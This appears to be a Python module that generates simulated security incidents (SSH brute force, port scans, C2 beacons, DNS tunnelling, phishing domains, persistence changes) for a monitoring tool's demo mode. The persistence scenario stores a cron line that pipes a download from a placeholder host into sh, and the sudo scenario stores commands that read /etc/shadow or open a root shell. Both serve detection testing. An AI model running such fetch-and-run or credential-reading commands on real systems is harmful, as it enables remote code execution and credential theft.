"""Alert scenarios for demo mode. Each scenario stores the events a real incident would produce; the normal detection
rules then decide whether to alert, so a demo exercises the same path as live monitoring.

Every address is from a documentation range (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24) and every domain ends in
.example, so nothing here points at a real host. `r` is a random.Random, so a seed repeats the same choices."""
import string, time
from core import db
from detectors.rules import dga_score

USERS = ["alice", "carol", "dave", "erin", "frank", "grace"]
SSH_NAMES = ["root", "admin", "test", "oracle", "ubuntu", "postgres", "git", "deploy"]
HOST_IP = "192.168.50.10"
SCENARIOS = {}                                      # id -> (title, function)


def scenario(sid, title):
    def deco(fn): SCENARIOS[sid] = (title, fn); return fn
    return deco


def attacker(r): return f"{r.choice(['192.0.2', '198.51.100', '203.0.113'])}.{r.randint(1, 254)}"
def token(r, n, chars=string.ascii_lowercase + string.digits): return "".join(r.choice(chars) for _ in range(n))


def tunnel_label(r):
    """32 characters of encoded-looking data that is not random enough to raise a DGA alert for every single query."""
    while True:
        s = "".join(r.choice("bcdfgklmnprstv") + r.choice("aeiou") for _ in range(16))
        if not dga_score(s + ".example")[0]: return s


def ev(source, kind, summary, data=None, **f):
    return db.insert_event(source, kind, summary=summary, data={**(data or {}), "simulated": True}, **f)


def conn_out(r, process, ip, port, exe=None, ts=None, **data):
    lport = r.randint(40000, 60000)
    return ev("connections", "conn_new", f"{process} → {ip}:{port}", {"exe": exe or f"/usr/bin/{process}", "status": "ESTABLISHED", **data},
              ts=ts or time.time(), direction="out", src_ip=HOST_IP, src_port=lport, dst_ip=ip, dst_port=port, proto="tcp",
              process=process, pid=r.randint(2000, 60000), user=r.choice(USERS))


def dns(r, domain, rcode="NOERROR", ts=None, process="browser", **data):
    return ev("dns", "dns_query", f"{domain} ({rcode})", {"qtype": "A", "rcode": rcode, **data}, ts=ts or time.time(),
              direction="out", src_ip=HOST_IP, domain=domain, process=process)


def ssh_fail(ip, user, ts):
    ev("auth", "ssh_failed", f"SSH login failed for {user} from {ip}", {"service": "sshd", "method": "password"},
       ts=ts, severity=1, direction="in", src_ip=ip, src_port=50000, user=user)


@scenario("ssh", "SSH login attack: brute force, sometimes from many addresses, sometimes successful")
def ssh(r, ctl):
    now, how = time.time(), r.choice(["single", "single", "network", "success"])
    ip, names = attacker(r), r.sample(SSH_NAMES, 3)
    if how == "network":
        net = ip.rsplit(".", 1)[0]
        ips = [f"{net}.{i}" for i in r.sample(range(1, 255), 4)]
        for i in range(12): ssh_fail(ips[i % 4], r.choice(names), now - 48 + i * 4)
        return
    n = r.randint(5, 9)
    for i in range(n): ssh_fail(ip, r.choice(names), now - (n - i) * 4)
    if how == "success":
        u = r.choice(USERS)
        ev("auth", "ssh_success", f"SSH login accepted for {u} from {ip}", {"service": "sshd", "method": "password"},
           ts=now, severity=2, direction="in", src_ip=ip, src_port=50001, user=u)


@scenario("login", "User login: repeated wrong passwords on this computer, sometimes followed by a login")
def login(r, ctl):
    now, u = time.time(), r.choice(USERS) + str(r.randint(1, 99))
    kind, svc = r.choice([("login_failed", "lightdm"), ("sudo_failed", "sudo")])
    n = r.randint(3, 6)
    for i in range(n):
        ev("auth", kind, f"{svc}: authentication failed for {u}", {"service": svc}, ts=now - (n - i) * 7, severity=1,
           direction="local", user=u)
    if r.random() < 0.4:
        ev("auth", "login_success", f"{u} logged in ({svc})", {"service": svc}, ts=now, direction="local", user=u)


@scenario("account", "Account change: new user, added to an admin group, or first use of sudo")
def account(r, ctl):
    u, how = "user" + token(r, 5), r.choice(["user_added", "group_member_added", "sudo"])
    if how == "sudo":
        cmd = r.choice(["/usr/bin/cat /etc/shadow", "/usr/sbin/useradd backup2", "/bin/bash"])
        ev("auth", "sudo", f"{u} ran as root: {cmd}", {"service": "sudo", "command": cmd, "target_user": "root", "tty": "pts/1"},
           severity=1, direction="local", user=u)
    else:
        text = f"new user {u}" if how == "user_added" else f"{u} added to group sudo"
        ev("auth", "user_added", text, {"service": "useradd", "action": how, "group": "sudo", "new_user": u}, severity=3,
           direction="local", user=u)


@scenario("bandwidth", "Bandwidth change: a sudden upload or download spike (the alert follows within 30 seconds)")
def bandwidth(r, ctl):
    ctl.boost(r.choice(["upload", "upload", "download"]), r.uniform(25e6, 70e6), 25)


@scenario("portscan", "Port scan: one address probes many ports")
def portscan(r, ctl):
    now, ip = time.time(), attacker(r)
    ports = r.sample([21, 22, 23, 25, 53, 80, 110, 139, 143, 443, 445, 993, 1433, 3306, 3389, 5432, 5900, 6379, 8080, 8443], r.randint(11, 18))
    for i, p in enumerate(ports):
        ev("sniffer", "syn_in", f"SYN {ip} → port {p}", ts=now - 10 + i * 0.5, direction="in", src_ip=ip, src_port=44000 + i,
           dst_ip=HOST_IP, dst_port=p, proto="tcp")


@scenario("listener", "New listening port: possible backdoor")
def listener(r, ctl):
    port, proc = r.randint(10000, 60000), r.choice(["nc", "python3", "socat", "updater"])
    ev("connections", "conn_listen", f"{proc} listening on 0.0.0.0:{port}/tcp", {"exe": f"/usr/bin/{proc}"}, direction="in",
       dst_ip="0.0.0.0", dst_port=port, proto="tcp", process=proc, pid=r.randint(2000, 60000), user=r.choice(USERS))


@scenario("c2", "Suspicious connection: a port used by remote-control tools, or regular call-home traffic")
def c2(r, ctl):
    now, ip, proc = time.time(), attacker(r), r.choice(["updater", "helper", "syncd"])
    if r.random() < 0.5:
        conn_out(r, proc, ip, r.choice([4444, 1337, 31337, 6667, 50050]))
    else:
        for i in range(9): conn_out(r, proc, ip, 443, ts=now - (8 - i) * 60 + r.uniform(-2, 2))


@scenario("malware", "Malware traffic: a program in /tmp using the network, or a blocklisted address")
def malware(r, ctl):
    ip = attacker(r)
    if r.random() < 0.5:
        conn_out(r, "." + token(r, 6), ip, 443, exe=f"/tmp/.{token(r, 8)}")
    else:
        conn_out(r, "browser", ip, 443, blocklists=[r.choice(["feodo", "spamhaus_drop", "ipsum_l3"])])


@scenario("dns", "Suspicious DNS: random-looking names, failed-lookup bursts or tunnelling")
def dns_abuse(r, ctl):
    now, how = time.time(), r.choice(["dga", "nx", "tunnel"])
    if how == "dga":
        dns(r, token(r, 22, "bcdfghjklmnpqrstvwxz0123456789") + ".example", process="svchelper")
    elif how == "nx":
        for i in range(22): dns(r, f"{token(r, 9)}.example", "NXDOMAIN", ts=now - 22 + i, process="svchelper")
    else:
        parent = f"cdn{r.randint(100, 9999)}.example"
        for i in range(42): dns(r, f"{tunnel_label(r)}.{parent}", ts=now - 42 + i, process="svchelper", qtype="TXT")


@scenario("phishing", "Phishing: a look-alike website is opened")
def phishing(r, ctl):
    brand, word = r.choice(["paypal", "microsoft", "netflix", "amazon"]), r.choice(["login", "verify-account", "secure-billing", "account-update"])
    dns(r, f"{brand}-{word}-{r.randint(10, 9999)}.example")


@scenario("persistence", "Startup change: a new cron job, service or SSH key")
def persistence(r, ctl):
    u = r.choice(USERS)
    cat, path, text, sus = r.choice([
        ("cron", f"/etc/cron.d/{token(r, 6)}", "*/5 * * * * root curl http://update.example/x | sh", ["curl", "| sh"]),
        ("systemd", f"/etc/systemd/system/{token(r, 6)}.service", "ExecStart=/tmp/run", ["/tmp/"]),
        ("ssh_keys", f"/home/{u}/.ssh/authorized_keys", "ssh-ed25519 (simulated key)", []),
        ("autostart", f"/home/{u}/.config/autostart/{token(r, 6)}.desktop", "Exec=/usr/bin/helper", [])])
    ev("persistence", "persist_added", f"{cat}: {path} added", {"category": cat, "path": path, "owner": u, "snippet": text,
       "suspicious": sus}, user=u)
